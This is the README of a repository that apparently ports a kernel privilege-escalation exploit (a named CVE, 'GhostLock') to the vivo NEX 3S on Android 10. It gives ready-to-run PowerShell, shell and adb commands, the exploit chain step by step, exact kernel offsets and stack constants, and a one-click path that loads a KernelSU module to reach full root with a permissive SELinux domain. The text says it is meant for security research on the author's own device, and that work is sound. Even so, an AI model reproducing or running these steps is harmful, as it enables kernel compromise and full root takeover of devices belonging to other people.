# GhostLock-PD1950

**CVE-2026-43499 在 vivo NEX 3S（PD1950 / V1950A，Android 10，kernel 4.19.81-perf+）上的可运行移植，外加基于它的 SukiSU LKM 单次启动 root 实验。**

本仓库是在 Redmi K40（alioth，4.19.157）公开 GhostLock 实现基础上，为 PD1950 重新标定栈几何、偏移和运行时发现步骤后的实机 PoC。它在 2026-12-23 的真实设备上完成了完整写入链，取得一致的内核域 `uid=euid=0`、全能力凭据。此后在 2026-12-26 发布了 [v2.0.0](https://github.com/ssaasec-eng/GhostLock-PD1950/releases/tag/v2.0.0)：用 GhostLock 载入实验 LKM，单次 boot 内取得真正的 `u:r:ksu:s0` root 与 App 授权。

> 仅支持表中所列精确固件/构建。其他构建请按 [docs/TECHNICAL.md](docs/TECHNICAL.md) 重新标定；硬套偏移可能直接重启设备。

## 当前进度（v2.0.0，2026-12-26）

最新 release：[v2.0.0 — PD1950 SukiSU one-click](https://github.com/ssaasec-eng/GhostLock-PD1950/releases/tag/v2.0.0)（prerelease，实验性）。一键脚本在真机跑了两轮，均 `SUCCESS`、验收 8 项全 PASS。

| 能力 | 状态 |
|---|---|
| GhostLock 内核域 root（原始 PoC，`gl12_nex fullroot`） | 已验证：`u:r:kernel:s0`、全能力 |
| GhostLock 载入 SukiSU LKM（单次 boot，不刷分区） | 已验证：`kernelsu ... Live` |
| 真实 `u:r:ksu:s0` root（`ksu-su -c id` / `ksud debug su`） | 已验证：uid=gid=0、`CapEff=0000003fffffffff` |
| `su` 授权链：原生 execve `/system/bin/su` 重定向到 `/data/adb/ksud`，allowlist 门控 | 已验证 |
| App UID 授权（KSU app profile ioctl）与未授权 UID 拒绝 | 已验证：UID 10226 允许进入 ksu 域，UID 10248 返回 rc=127 |
| 授权保存到 `/data/adb/ksu/.allowlist`（内核格式） | 已写入：792 字节，magic `0x7f4b5355`，version 4，profile 784 字节 |
| SukiSU 管理器 UI 启动并识别内核 | **未完成**：加载实验模块后第三方 App 启动 SIGABRT，根因未定位 |
| 强制 SELinux 策略（`ksu` 目前 permissive） | **未完成** |
| 跨重启自动恢复 | 未实现（目标只要求单次 boot；重启后模块、`ksu` 类型、内核 allowlist 均消失） |

## SukiSU 一键实验（v2.0.0）

在原始 GhostLock 内核域 root PoC 之上，本仓库现已打通 **单次 boot 内的真 ksu 域 root + App 授权**。从普通 adb shell 一条命令完成全部步骤：

```powershell
powershell -NoProfile -ExecutionPolicy Bypass -File scripts\run_oneclick_ksu.ps1
```

脚本流程（每步不达标即非零退出）：

1. 重启到干净 boot，等 `sys.boot_completed=1`；
2. 逐个 push 并对主机/设备双端校验 SHA-256；
3. `LD_PRELOAD=... h.so ./gl12_nex fullroot` 载入模块，轮询 `/proc/modules` 到 `Live`；
4. 以 `ksud debug su` 提权执行 `apply_ksu_policy.sh`，写入 `type ksu domain` + `permissive ksu`；
5. `ksu_appctl grant <uid> <key> /data/adb/ksu/.allowlist`，由内核回读 `granted=1`；
6. `ksu_verify.sh` 跑验收，输出 `SUMMARY failures=0`。

可选参数：`-SkipReboot`、`-GrantUid 10227 -GrantKey me.weishu.kernelsu`、`-DeniedUid 10248`、`-Serial <设备>`。

实测终点：

```text
kernelsu 417792 1 - Live 0x0000000000000000 (OE)
getenforce -> Enforcing

/data/local/tmp/ksu-su -c id
uid=0(root) gid=0(root) groups=0(root) context=u:r:ksu:s0

/data/local/tmp/execsu id 10226   -> uid=0(root) context=u:r:ksu:s0
/data/local/tmp/execsu id 10248   -> execv: No such file or directory, rc=127

UID_GRANTED_ROOT uid=10226 granted=1
GET_APP_PROFILE uid=10226 key=com.sukisu.nova allow_su=1 use_default=1
NEW_GET_ALLOW_LIST count=1 total=1 uids=[10226]
.allowlist size=792, FILE_MAGIC 0x7f4b5355, version 4, profile 784 bytes
```

### 这一版修了什么

- **同名 shim 自递归**：`compat/shims419.c` 用 `kallsyms_lookup_name` 转发与内核同名的包装函数时，会解析回模块自身，形成尾调用死循环（内核栈里 `ebitmap_set_bit` / `__rcu_read_lock` 原地自旋）。已改为唯一名 `ksu_shim_*`。
- **内核缺 `ebitmap_set_bit`**：PD1950 kallsyms 有 `ebitmap_get_bit`、`avtab_*`、`hashtab_*`，没有 `ebitmap_set_bit`；原 shim 返回 `-ENOSYS`，新类型写进 symtab 后属性位图/permissive 位图未置位，`security_secctx_to_secid("u:r:ksu:s0")` 失败。现按 Linux 4.19 算法在模块内实现，节点取自 `ebitmap_node_cachep`。
- **4.19 live policydb**：`handle_sepolicy` 在 `LINUX_VERSION_CODE < 5.7` 分支原地改 `selinux_state.ss->policydb`，失败不可回滚；`ksud sepolicy patch` 的 rc0 只说明 parser 接受，策略是否落地必须读 `ksu_appctl status`。
- **RCU**：`__rcu_read_unlock` 用内核导出实现；`__rcu_read_lock` 做真实的 PREEMPT_RCU 嵌套计数（`current->rcu_read_lock_nesting`，偏移 `0x488`，由 vendor 布局 `0x4a8` 减去 pid/tgid/real_parent 的实测位移 `0x20` 得到）。
- **su 入口**：tracepoint 在 `execve` 识别 `argv[0]=="su"` 或以 `/su` 结尾，allowlist 通过后 `escape_with_root_profile()`；本机 `/system/bin/su` 不存在，命中该路径时把文件名寄存器指向用户栈备用区里的 `/data/adb/ksud`（与 `/system/bin/su` 等长，避免改写只读串）。`ksu-su` 用 `exec -a su` 走同一条链。

完整步骤、物料哈希表、判据与失败模式见 [docs/ONE_CLICK_KSU.md](docs/ONE_CLICK_KSU.md)，release 说明见 [docs/RELEASE_v2.0.0.md](docs/RELEASE_v2.0.0.md)。旧版 shell 域 PoC（`scripts/run_sukisu.ps1`、[docs/SUKISU_POC.md](docs/SUKISU_POC.md)、[docs/HANDOFF.md](docs/HANDOFF.md)）仍然保留，作为历史阶段与回退路径。

### 已知回归与未完成项

- **加载本模块后，第三方 App 启动会 SIGABRT**：干净 boot 未加载模块时，官方 SukiSU Nova 与旧版 KernelSU 管理器主进程均能存活；加载模块到 `Live` 后两者启动即 `Fatal signal 6 (SIGABRT)`、`crash_dump helper failed to exec`，没有 Java/native 栈。已逐个二分排除 permissive/allowlist、空 RCU、`sys_enter` tracepoint、整个 `ksu_syscall_hook_manager_init`、`ksu_syscall_hook_init`，仍未定位到具体初始化项。**因此管理器 UI 目前无法启动，也无法识别内核。**
- `ksu` 类型是 **permissive**，不是最小强制策略。
- 授权由本仓库自研的 `ksu_appctl` 完成，绕过管理器 UI 与 `ksud` 内置授权命令；实验构建的 `only_manager()` 额外接受 `uid==0`。
- 内核异步 `ksu_persistent_allow_list()` 本次未观察到落盘；`.allowlist` 由 `ksu_appctl` 按内核格式写出，未验证重启自动加载。
- **仅实验设备使用，不要用于日常机。**

## 已验证目标

| 项 | 值 |
|---|---|
| 机型 | vivo NEX 3S / V1950A / PD1950 |
| SoC | Snapdragon 865（SM8250，8 核） |
| Android | 10 / SDK 29 |
| 内核 | `4.19.81-perf+ #1 SMP PREEMPT Mon Apr 28 00:30:56 CST 2025 aarch64` |
| 编译器 | clang 8.0.12 |
| 固件 | `PD1950_A_7.9.35` |
| 起始权限 | adb shell，`uid=2000`，`u:r:shell:s0` |
| 原始 PoC 实测结果 | `uid=0 euid=0`，`CapPrm/CapEff/CapBnd=0000003fffffffff`，`u:r:kernel:s0` |
| v2.0.0 实测结果 | `u:r:ksu:s0`，`uid=gid=0`，全能力，Enforcing 全局策略下 `ksu` 域 permissive |

## 实机结果（原始 GhostLock PoC）

成功进程最终在进程内执行 `getuid()`、`geteuid()`，并把结果编码进线程名：

```text
# cat /proc/11037/comm
R0_0

# grep -E '^(Name|Uid|Cap)' /proc/11037/status
Name:   R0_0
Uid:    0   0   4294967279  0
CapInh: 0000000000000000
CapPrm: 0000003fffffffff
CapEff: 0000003fffffffff
CapBnd: 0000003fffffffff
CapAmb: 0000000000000000

# cat /proc/11037/attr/current
u:r:kernel:s0
```

`R0_0` 表示进程内真实的 `getuid()==0` 且 `geteuid()==0`，不是仅 `/proc` 的显示字段。PID 每次运行不同；一次实际运行的证据摘录见 [docs/EVIDENCE.md](docs/EVIDENCE.md)。

> `Uid` 第二/第三个字段可能显示异常值：写入原语附带写会污染 `init_cred+8` 的 gid/suid 字段。真实 uid、effective uid 与 fsuid 均为 0；`getuid/geteuid` 已实测为 0，且有效 capabilities 为完整 `0x3fffffffff`。这是原始内核域 root 的已知附带损伤。

## 一键运行（原始 GhostLock 路径）

### Windows PowerShell

要求：`adb` 在 PATH 中，手机已授权 USB 调试，系统为上述精确固件。

```powershell
.\scripts\run_exploit.ps1 -Retries 3
```

指定设备：

```powershell
.\scripts\run_exploit.ps1 -Serial fe07f865 -Retries 3
```

脚本会：

1. 每次尝试前检查/等待 `sys.boot_completed=1`；
2. push `bin/ghostlock-pd1950` 到 `/data/local/tmp/gl12_nex` 并校验 SHA-256；
3. `setprop security.perf_harden 0`；
4. 后台启动 `gl12_nex fullroot`；
5. 轮询 `/proc/<pid>/comm`，看到 `R0_0` 即报告 root 成功并打印 `/proc/<pid>/status` 的关键字段；
6. 失败或超时且 `-Retries` 未耗尽时 `adb reboot`、等待开机再试。

成功后脚本**不会杀死进程**。主进程停在 `pause()`，W/T1/T2 线程仍在内核中保留残余对象；重启即可清理。

### Linux / macOS

```bash
chmod +x scripts/run_exploit.sh
ADB=adb SERIAL=fe07f865 RETRIES=3 ./scripts/run_exploit.sh
```

### 手动运行

```bash
adb -s fe07f865 push bin/ghostlock-pd1950 /data/local/tmp/gl12_nex
adb -s fe07f865 shell 'chmod 755 /data/local/tmp/gl12_nex; setprop security.perf_harden 0'
adb -s fe07f865 shell 'nohup /data/local/tmp/gl12_nex fullroot >/dev/null 2>&1 & echo launched'

# 稍后：
adb -s fe07f865 shell 'for P in $(pidof gl12_nex); do echo $P $(cat /proc/$P/comm 2>/dev/null); done'
```

看到 `<pid> R0_0` 即成功。若看到 `R2000_2000`，表示 `real_cred` stage 成功但 `cred` stage 在重试后仍未命中；需要重启再试。

## 运行模式与判据

`gl12_nex` 内置多个用于验证和调试的模式：

| 模式 | 行为 | 预期结果 |
|---|---|---|
| `fullroot` | 两 stage 写 `real_cred`，重试写 `cred` | 成功进程 comm=`R0_0` |
| `zerocomm` | 零写形状 `*(main->comm)=0` | 存活，comm 全零 |
| `writetest` | 把可写 W-stack 指针写入 main->comm | comm 字节等于该指针小端值 |
| `initptr` | 把 `init_cred` 指针写入 main->comm | comm 字节等于 `init_cred` 地址字节 |
| `spinreal` | 仅写 `main->real_cred=init_cred` 后 pause | 外部 `/proc/status` Uid 0、全 caps |
| `schedw` | 直接 `sched_setscheduler(W)` + HB perf/stack 诊断 | 调试重试循环 |
| `leak` | 只读 slide/current 泄漏 | 不触发写 |

正常用户只需 `fullroot`。其余模式用于回归和二次开发。

## 利用链概要

```text
security.perf_harden=0（Android 10 框架开关，非漏洞）
  │
  ├─ perf sample IP 热点投票 → KASLR slide
  ├─ perf sample x23 @ prepare_creds 窗口 → current task_struct
  ├─ W 线程自采样 x31 多数票 → W 的 16 KiB 内核栈基址
  │
  ├─ 原版 alioth 五线程：W / H / T1 / T2 / H_B
  │    W 超时回滚 → CVE-2026-43499 的错误 pi_blocked_on 清理
  │
  ├─ W 返回后调用 setsockopt(MCAST_BLOCK_SOURCE)
  │     do_ip_setsockopt 先 raw copy 0x108 字节，再因 family 校验返回 -99
  │     复制的目标栈槽正是悬空 rt_mutex_waiter
  │     stamp 后禁止任何 syscall，避免覆盖伪造 waiter
  │
  ├─ fake rt_mutex 放在本次 stamp 已经清零的 W-0x60 栈缓冲
  │     owner==0，waiter.task=真实 init_task
  │
  ├─ HB 调 FUTEX_LOCK_PI(Bf) → rt_mutex_adjust_prio_chain 消费伪造 waiter
  │     rb_erase_cached 将“写入值”写到目标地址
  │
  ├─ stage 1: *(main->real_cred = main+0x7d0) = &init_cred
  └─ stage 2: *(main->cred = main+0x618) = &init_cred（重试至多3次）
```

PD1950 的关键实测常量：

| 常量 | 值 | 依据 |
|---|---:|---|
| `WAITER_DEPTH` | `0x320` | do_futex SP depth `0x400`，waiter=`sp+0xe0` |
| `STAMP_DEPTH` | `0x3a0` | do_ip_setsockopt SP depth `0x3c0`，buf=`sp+0x20` |
| stamp buffer→waiter | `0x80` | `0x3a0 - 0x320` |
| `W` | `stack_base+0x3ce0` | HB perf `x25` 实测 |
| fake_lock | `stack_base+0x3c80` | `W-0x60`，stamp 后明确为零 |
| `init_cred` offset | `0x23b6d30` | 重定位/能力模式/跨项目结果交叉验证 |
| `TASK_REAL_CRED` | `0x7d0` | 反汇编/外部 `/proc` 效果实测 |
| `TASK_CRED` | `0x618` | `__arm64_sys_getuid` 读取 `[sp_el0_task+0x618]` |

完整技术细节、反汇编片段、失败路径和最终修复见 [docs/TECHNICAL.md](docs/TECHNICAL.md)。

## 关键移植修正

仅复制 alioth 常量不能工作，本移植确认并修复了以下差异：

1. **PD1950 的栈深度不同**
   - alioth `WAITER_DEPTH=0x328`；PD1950 实测为 `0x320`。
2. **current 泄漏方式**
   - alioth 的 `__schedule` `x25/x20` 方法在 PD1950 不成立（会拿到内核镜像地址）；
   - 改为 perf 采样 `prepare_creds+0x34..+0x124` 的 `x23`（`mrs x23,sp_el0`）。
3. **MCAST_BLOCK_SOURCE 的 family 重叠**
   - PD1950 `delta=0x80`，`W_RIGHT` 落在 `buf+0x88`，与第二个 `AF_INET` family 校验重叠，setsockopt 返回 `-99`；
   - `do_ip_setsockopt` 的 `__arch_copy_from_user` 在 family 校验前已复制完整 0x108 字节，因此 stamp 仍有效。
4. **stamp 后不能再有 syscall**
   - 开发期在 stamp 后加过一次 `mark("raw-stamp-done")`，会让 W 再进内核写日志并覆盖伪造 waiter；
   - 最终路径在 stamp 返回后只做用户态 atomic store/spin。
5. **fake lock 位置**
   - `stack_base+0x100` 在 PD1950 不保证为零，导致 `qspin_trylock` 永久重试；
   - `W+0x18` 的 owner 非零布局在 HB 消费时复位；
   - 最终使用 `W-0x60=stack_base+0x3c80`，这是 raw stamp 明确清零的 0x20 字节，且不与 waiter 树字段重叠。
6. **写入方向**
   - PD1950 实例实测 `parent_color=V, rb_right=X, rb_left=0` 得到 `*(X)=V`，附带写 `*(V+8)=X`；
   - 先用 `comm` 零写、指针写、`init_cred` 指针写三个 oracle 验证，再做 cred 替换。

## 已知限制与风险

- **仅适用于精确目标构建**：其他 PD1950 固件/内核版本必须先重做偏移和栈测量。
- **概率性**：漏洞触发和写落地并非每轮必中；成功通常需要多次干净重启。`fullroot` 对第二个 stage 最多自动重试3次，外层重试由运行脚本控制。
- **临时 root**：不修改磁盘，不改 boot，重启后消失。
- **原始 PoC 不是交互式 root shell**：成功进程处于 `u:r:kernel:s0`，SELinux kernel 域禁止 shell_exec、写 `/data/local/tmp` 等。v2.0.0 的 LKM 路径则把授权进程切到 `u:r:ksu:s0`（permissive），可直接执行 root 命令并访问 `/data/adb`。
- **附带写污染（原始 PoC）**：写 `real_cred`/`cred` 时附带写会改坏 `init_cred` 的 gid/suid/saved uid 字段；真实/有效/fs uid 为 0 且全 caps 有效。不要假设 `/proc/status` 四个 Uid 字段全为正常 0。
- **主进程成功后不能依赖 stdout 日志**：进入 kernel 域后写 `/data/local/tmp` 受 SELinux 拒绝，最终成功以外部读取 `/proc/<pid>/comm == R0_0` 为准。
- **残余线程/危险对象**：成功后主进程 pause，W/T1/T2 等可能保留；下一次使用前重启设备。
- **实验 LKM 会破坏 App 启动**：加载 `kernelsu-pd1950-v3.0.0-ksu.ko` 后第三方 App 主线程 SIGABRT，根因未定位（见上文“已知回归与未完成项”）；管理器 UI 因此不可用，授权靠 `ksu_appctl`。
- **需要 `security.perf_harden=0`**：Android 10 的框架开关，adb shell 可设置，重启后恢复。不是漏洞。

## 与 CVE-2026-143204 / UAR 配套研究的关系

本仓库来自同一台 PD1950 上的组合研究：

- **最终一键 `fullroot` 是纯 GhostLock 路径**：运行时不需要 UAR 进程、root daemon、helper 或任何用户态 root shell；只从 adb shell uid2000 开始。
- 开发过程中同设备另一条独立路径 **CVE-2026-143204（UAR）** 取得了内核域 root 和 fake-shell euid0，并提供了跨项目交叉验证：
  - 独立确认 `init_cred`、`selinux_state`、`install_exec_creds` 的 PD1950 链接地址；
  - kernel 域 root 的 `/proc/self/stack` 可读、kallsyms/tracefs/BPF/panic sysctl 等接口被 SELinux 拒绝的负结果，帮助排除了无效观测路线；
  - 其 `__sock_wfree` 非致命 oracle 与 uid0 daemon 说明了同一目标上可观测性的边界。
- UAR 的源码、kernel-domain root 进程、fake-shell daemon 和 helper **不包含在本发布目录**，也不是本 PoC 的运行时依赖。本仓库只包含 GhostLock PD1950 适配代码、二进制、构建/运行脚本与文档。

## 仓库结构

```text
ghostlock-pd1950/
├── README.md
├── LICENSE                       GPL-2.0（继承上游 GhostLock）
├── NOTICE.md                     上游归属与 PD1950 修改说明
├── VERSION                       2.0.0
├── SHA256SUMS
├── bin/
│   ├── ghostlock-pd1950          已编译 ARM64 GhostLock PoC
│   ├── ksu_handoff.so            加载 LKM 的 handoff 预加载库
│   ├── ksud                      从 SukiSU Nova v3.0.0 APK 提取的用户态 ksud
│   ├── ksu-su                    `exec -a su /data/local/tmp/ksud "$@"` 包装脚本
│   ├── execsu                    指定 UID 后 execve /system/bin/su 的测试程序
│   ├── ksu_appctl                KSU app profile / allowlist ioctl 授权工具
│   └── stackprobe_nex            PD1950 栈几何只读探针
├── src/
│   ├── gl12_pd1950.c             完整源码（含 fullroot 与诊断模式）
│   └── target_pd1950.h           PD1950 偏移与栈常量
├── lkm/sukisu/
│   ├── kernelsu-pd1950-v3.0.0-ksu.ko   本版实验 LKM（SHA-256 6f233837…165b988）
│   ├── kernelsu-pd1950-v3.0.0.ko       旧版基线 LKM
│   ├── compat/、overrides/、patches/、mod_glue.c、build.sh
├── scripts/
│   ├── run_oneclick_ksu.ps1      v2.0.0 一键：载入 LKM + ksu 域 + App 授权 + 验收
│   ├── ksu_verify.sh             设备侧验收脚本（8 项检查）
│   ├── apply_ksu_policy.sh       设备侧 SELinux 策略注入
│   ├── run_sukisu.ps1            旧版 shell 域一键 PoC
│   ├── run_exploit.ps1 / .sh     原始 GhostLock 一键运行/重试
│   └── build.ps1 / build.sh      使用 Android NDK 重建
├── tools/
│   └── stackprobe_nex.c          只读 perf 栈探针源码
└── docs/
    ├── ONE_CLICK_KSU.md          v2.0.0 操作步骤、物料哈希、判据、失败模式
    ├── RELEASE_v2.0.0.md         v2.0.0 release 说明
    ├── SUKISU_POC.md             旧版 shell 域 PoC 说明
    ├── HANDOFF.md                旧版交接记录
    ├── TECHNICAL.md              原理、常量、失败路径与最终修复
    └── EVIDENCE.md               最终成功与关键 oracle 实机摘录
```

## 重建

需要 Android NDK（r26+ / r29 均可）的 `aarch64-linux-android29-clang`：

```powershell
$env:ANDROID_NDK_HOME = 'C:\Android\Sdk\ndk\29.0.13113456'
.\scripts\build.ps1
```

```bash
export ANDROID_NDK_HOME=$HOME/Android/Sdk/ndk/29.0.13113456
./scripts/build.sh
```

输出到 `build/ghostlock-pd1950` 与 `build/stackprobe_nex`。

## 许可与归属

本仓库是 GPL-2.0 衍生作品，基于 VastCoreOS3/GhostLock_CVE_2026-43499-4.19_alioth 的 `gl12.c` 及上游 GhostLock 工作。详细上游链、修改范围见 [NOTICE.md](NOTICE.md) 与 [LICENSE](LICENSE)。

## 研究用途

本项目用于自有设备的内核安全研究、漏洞复现与防御验证。它会触发内核 UAF/内存写入并导致部分尝试重启、数据目录损坏或系统不稳定；运行前备份重要数据，并在每次重启后重新 push 与核对哈希。
